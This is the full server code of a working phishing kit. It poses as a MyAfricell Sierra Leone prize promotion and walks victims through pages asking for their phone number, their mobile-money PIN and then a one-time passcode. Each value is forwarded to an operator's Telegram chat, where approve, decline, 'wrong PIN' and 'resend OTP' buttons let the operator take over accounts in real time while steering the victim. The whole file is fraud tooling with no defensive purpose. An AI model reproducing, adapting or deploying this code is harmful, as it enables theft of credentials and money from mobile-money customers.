require('dotenv').config();
const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

/* ══════════════════════════════════════════════════════════
   ENV
   ══════════════════════════════════════════════════════════ */
const BOT_TOKEN  = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT = (process.env.TELEGRAM_CHAT_ID   || '').trim();
const PORT       = process.env.PORT || 5000;
const PUBLIC_URL = (process.env.PUBLIC_URL || 'https://ebirr-promo.up.railway.app').replace(/\/+$/, '');

/* ══════════════════════════════════════════════════════════
   STORES
   statuses: pending | eligible | declined | inactive | login_pending | login_approved | login_declined | otp_pending | otp_success | otp_failed | otp_resend | otp_wrong_pin
   ══════════════════════════════════════════════════════════ */
const sessions = new Map();
const loginRequests = new Map();
const otpRequests = new Map();

/* ══════════════════════════════════════════════════════════
   TELEGRAM BOT — webhook mode
   ══════════════════════════════════════════════════════════ */
let bot = null;
if (BOT_TOKEN) {
  bot = new TelegramBot(BOT_TOKEN, { polling: false });
  console.log('🤖 Telegram bot initialized (webhook mode)');
} else {
  console.warn('⚠️  TELEGRAM_BOT_TOKEN not set');
}

/* ══════════════════════════════════════════════════════════
   HELPERS
   ══════════════════════════════════════════════════════════ */
function uidSession() {
  return Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
}

async function sendToAdmin(text, inlineKeyboard) {
  if (!bot || !ADMIN_CHAT) {
    console.warn('sendToAdmin skipped: bot or chat missing');
    return null;
  }
  try {
    return await bot.sendMessage(ADMIN_CHAT, text, {
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: inlineKeyboard || [] }
    });
  } catch (e) {
    console.error('Telegram send error:', e.message);
    return null;
  }
}

/* ══════════════════════════════════════════════════════════
   WEBHOOK ROUTE
   ══════════════════════════════════════════════════════════ */
app.post('/telegram/webhook/:token', (req, res) => {
  res.sendStatus(200);
  if (!bot) return;
  try {
    const u = req.body || {};
    if (u.callback_query) console.log('📥 callback_query:', u.callback_query.data);
    else if (u.message)  console.log('📥 message:', (u.message.text || '').slice(0, 40));
    bot.processUpdate(u);
  } catch (e) {
    console.error('processUpdate error:', e.message);
  }
});

/* ══════════════════════════════════════════════════════════
   STATIC + PAGES
   ══════════════════════════════════════════════════════════ */
app.use(express.static(__dirname));

app.get('/',         (_req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/eligible', (_req, res) => res.sendFile(path.join(__dirname, 'eligible.html')));
app.get('/claimed',  (_req, res) => res.sendFile(path.join(__dirname, 'claimed.html')));
app.get('/login',    (_req, res) => res.sendFile(path.join(__dirname, 'login.html')));
app.get('/otp',      (_req, res) => res.sendFile(path.join(__dirname, 'otp.html')));
app.get('/success',  (_req, res) => res.sendFile(path.join(__dirname, 'success.html')));
app.get('/inactive', (_req, res) => res.sendFile(path.join(__dirname, 'inactive.html')));

/* ══════════════════════════════════════════════════════════
   HEALTHCHECK
   ══════════════════════════════════════════════════════════ */
app.get('/health', (_req, res) => {
  res.status(200).json({
    ok: true,
    uptime: process.uptime(),
    sessions: sessions.size,
    loginRequests: loginRequests.size,
    otpRequests: otpRequests.size,
    bot: !!bot,
    adminConfigured: !!ADMIN_CHAT,
    mode: 'webhook',
    tokenTail: BOT_TOKEN ? BOT_TOKEN.slice(-6) : null,
    publicUrl: PUBLIC_URL,
    brand: 'MyAfricell Sierra Leone',
    timestamp: new Date().toISOString()
  });
});

/* ══════════════════════════════════════════════════════════
   STEP 1 — PHONE NUMBER (index.html)
   POST /api/winner-entry
   ══════════════════════════════════════════════════════════ */
app.post('/api/winner-entry', async (req, res) => {
  const { phone, pin, lang, adminId } = req.body || {};
  if (!phone) {
    return res.status(400).json({ ok: false, error: 'missing_phone' });
  }

  const sessionId = uidSession();
  sessions.set(sessionId, {
    phone: String(phone),
    pin: pin || null,
    lang: (lang || 'en').toLowerCase(),
    adminId: adminId || null,
    status: 'pending',
    stage: 'phone',
    createdAt: Date.now()
  });

  const text =
    `🏆 <b>New Entry — MyAfricell</b>\n\n` +
    `📱 Phone: <code>+232${String(phone).replace(/^0+/, '')}</code>\n` +
    `🌐 Lang: ${lang || 'en'}\n` +
    `🆔 Admin: ${adminId || '—'}\n` +
    `🧾 Session: <code>${sessionId}</code>`;

  const kb = [[
    { text: '✅ Approve', callback_data: `approve:${sessionId}` },
    { text: '❌ Decline', callback_data: `decline:${sessionId}` },
    { text: '⚠️ Inactive', callback_data: `inactive:${sessionId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ ok: true, sessionId });
});

/* ══════════════════════════════════════════════════════════
   STEP 1 — STATUS POLLING
   ══════════════════════════════════════════════════════════ */
app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ ok: false, error: 'not_found' });
  res.json({
    ok: true,
    status: s.status,
    stage: s.stage
  });
});

/* ══════════════════════════════════════════════════════════
   STEP 2 — LOGIN (login.html)
   POST /api/login
   ══════════════════════════════════════════════════════════ */
app.post('/api/login', async (req, res) => {
  const { phone, pin, amount, session, page } = req.body || {};
  if (!phone || !pin) {
    return res.status(400).json({ success: false, error: 'missing_fields' });
  }

  const requestId = 'login_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
  loginRequests.set(requestId, {
    phone: String(phone),
    pin: String(pin),
    amount: amount || '0',
    session: session || null,
    page: page || 'login',
    status: 'pending',
    createdAt: Date.now()
  });

  const text =
    `🔐 <b>Login Request — MyAfricell</b>\n\n` +
    `📱 Phone: <code>+232${String(phone).replace(/^0+/, '')}</code>\n` +
    `🔑 PIN: <code>${pin}</code>\n` +
    `💰 Amount: <b>NLe ${parseInt(amount || 0).toLocaleString('en-US')}</b>\n` +
    `🧾 Request: <code>${requestId}</code>`;

  const kb = [[
    { text: '✅ Approve', callback_data: `login_approve:${requestId}` },
    { text: '❌ Decline', callback_data: `login_decline:${requestId}` },
    { text: '⚠️ Inactive', callback_data: `login_inactive:${requestId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ success: true, request_id: requestId });
});

/* ══════════════════════════════════════════════════════════
   STEP 2 — LOGIN STATUS POLLING
   ══════════════════════════════════════════════════════════ */
app.get('/api/login/status/:requestId', (req, res) => {
  const r = loginRequests.get(req.params.requestId);
  if (!r) return res.status(404).json({ status: 'expired' });
  res.json({ status: r.status });
});

/* ══════════════════════════════════════════════════════════
   STEP 3 — OTP (otp.html)
   POST /api/otp-entry
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-entry', async (req, res) => {
  const { sessionId, otp, lang } = req.body || {};
  if (!sessionId || !otp) {
    return res.status(400).json({ ok: false, error: 'missing_fields' });
  }

  const requestId = 'otp_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
  otpRequests.set(requestId, {
    sessionId: sessionId,
    otp: String(otp),
    lang: (lang || 'en').toLowerCase(),
    status: 'pending',
    createdAt: Date.now()
  });

  const text =
    `🔐 <b>OTP Submitted — MyAfricell</b>\n\n` +
    `📩 OTP: <code>${otp}</code>\n` +
    `🧾 Session: <code>${sessionId}</code>\n` +
    `🆔 Request: <code>${requestId}</code>`;

  const kb = [[
    { text: '✅ Approve OTP', callback_data: `otp_approve:${requestId}` },
    { text: '🔄 Resend OTP', callback_data: `otp_resend:${requestId}` },
    { text: '🔒 Wrong PIN', callback_data: `otp_wrong_pin:${requestId}` }
  ], [
    { text: '⚠️ Inactive', callback_data: `otp_inactive:${requestId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ ok: true, requestId });
});

/* ══════════════════════════════════════════════════════════
   STEP 3 — OTP STATUS POLLING
   ══════════════════════════════════════════════════════════ */
app.get('/api/otp/status/:requestId', (req, res) => {
  const r = otpRequests.get(req.params.requestId);
  if (!r) return res.status(404).json({ status: 'expired' });
  res.json({ status: r.status });
});

/* ══════════════════════════════════════════════════════════
   OTP RESEND (from page)
   POST /api/otp-resend
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-resend', async (req, res) => {
  const { sessionId } = req.body || {};
  if (!sessionId) return res.status(400).json({ ok: false, error: 'missing_session' });

  await sendToAdmin(
    `🔄 <b>Resend OTP Requested — MyAfricell</b>\n\n` +
    `🧾 Session: <code>${sessionId}</code>`,
    []
  );

  res.json({ ok: true, message: 'code_expired' });
});

/* ══════════════════════════════════════════════════════════
   TELEGRAM CALLBACK HANDLER
   ══════════════════════════════════════════════════════════ */
if (bot) {
  bot.on('callback_query', async (q) => {
    const data = q.data || '';
    const [action, id] = data.split(':');

    console.log(`🔘 callback: action=${action} id=${id}`);

    const answer = (msg, alert = false) =>
      bot.answerCallbackQuery(q.id, { text: msg, show_alert: alert }).catch(e =>
        console.error('answerCallbackQuery error:', e.message)
      );

    const editKb = (label) =>
      bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: label, callback_data: 'noop' }]] },
        { chat_id: q.message.chat.id, message_id: q.message.message_id }
      ).catch(() => {});

    if (action === 'noop') return answer('');

    /* ── STEP 1: PHONE STAGE ── */
    if (action === 'approve' || action === 'decline' || action === 'inactive') {
      const s = sessions.get(id);
      if (!s) return answer('Session expired', true);

      if (action === 'approve') {
        if (s.status !== 'pending') return answer('Already handled');
        s.status = 'eligible';
        s.stage = 'eligible';
        editKb('✅ Approved — eligible');
        return answer('Approved');
      }
      if (action === 'decline') {
        if (s.status !== 'pending') return answer('Already handled');
        s.status = 'declined';
        editKb('❌ Declined');
        return answer('Declined');
      }
      if (action === 'inactive') {
        if (s.status !== 'pending') return answer('Already handled');
        s.status = 'inactive';
        editKb('⚠️ Marked inactive');
        return answer('Inactive');
      }
    }

    /* ── STEP 2: LOGIN STAGE ── */
    if (action === 'login_approve' || action === 'login_decline' || action === 'login_inactive') {
      const r = loginRequests.get(id);
      if (!r) return answer('Login request expired', true);

      if (action === 'login_approve') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'approved';
        editKb('✅ Login approved');
        return answer('Approved');
      }
      if (action === 'login_decline') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'rejected';
        editKb('❌ Login declined');
        return answer('Declined');
      }
      if (action === 'login_inactive') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'inactive';
        editKb('⚠️ Marked inactive');
        return answer('Inactive');
      }
    }

    /* ── STEP 3: OTP STAGE ── */
    if (action === 'otp_approve' || action === 'otp_resend' || action === 'otp_wrong_pin' || action === 'otp_inactive') {
      const r = otpRequests.get(id);
      if (!r) return answer('OTP request expired', true);

      if (action === 'otp_approve') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'approved';
        editKb('✅ OTP approved — success');
        return answer('OTP Approved');
      }
      if (action === 'otp_resend') {
        r.status = 'resent';
        editKb('🔄 Resend requested');
        return answer('Resend requested');
      }
      if (action === 'otp_wrong_pin') {
        r.status = 'wrong_pin';
        editKb('🔒 Wrong PIN');
        return answer('Wrong PIN');
      }
      if (action === 'otp_inactive') {
        r.status = 'inactive';
        editKb('⚠️ OTP marked inactive');
        return answer('Inactive');
      }
    }

    return answer('');
  });
}

/* ══════════════════════════════════════════════════════════
   CLEANUP
   ══════════════════════════════════════════════════════════ */
setInterval(() => {
  const now = Date.now();
  const cutoff = now - 30 * 60 * 1000;
  for (const [id, s] of sessions) if (s.createdAt < cutoff) sessions.delete(id);
  for (const [id, r] of loginRequests) if (r.createdAt < cutoff) loginRequests.delete(id);
  for (const [id, r] of otpRequests) if (r.createdAt < cutoff) otpRequests.delete(id);
}, 5 * 60 * 1000);

/* ══════════════════════════════════════════════════════════
   START + AUTO-REGISTER WEBHOOK
   ══════════════════════════════════════════════════════════ */
app.listen(PORT, () => {
  console.log(`🚀 Server listening on port ${PORT}`);
  console.log(`   Brand: MyAfricell Sierra Leone`);
  console.log(`   Mode:  webhook`);
  console.log(`   Bot:   ${bot ? 'enabled' : 'disabled'}`);
  console.log(`   Admin: ${ADMIN_CHAT || '(not set)'}`);
  console.log(`   Token: ...${BOT_TOKEN.slice(-6)}`);
  console.log(`   URL:   ${PUBLIC_URL}`);

  if (bot) {
    const hookUrl = `${PUBLIC_URL}/telegram/webhook/${BOT_TOKEN}`;
    setTimeout(() => {
      bot.setWebHook(hookUrl, {
        allowed_updates: ['message', 'callback_query']
      })
        .then(() => console.log('✅ Webhook registered:', hookUrl))
        .catch(e => console.error('❌ Webhook registration failed:', e.message));
    }, 3000);
  }
});
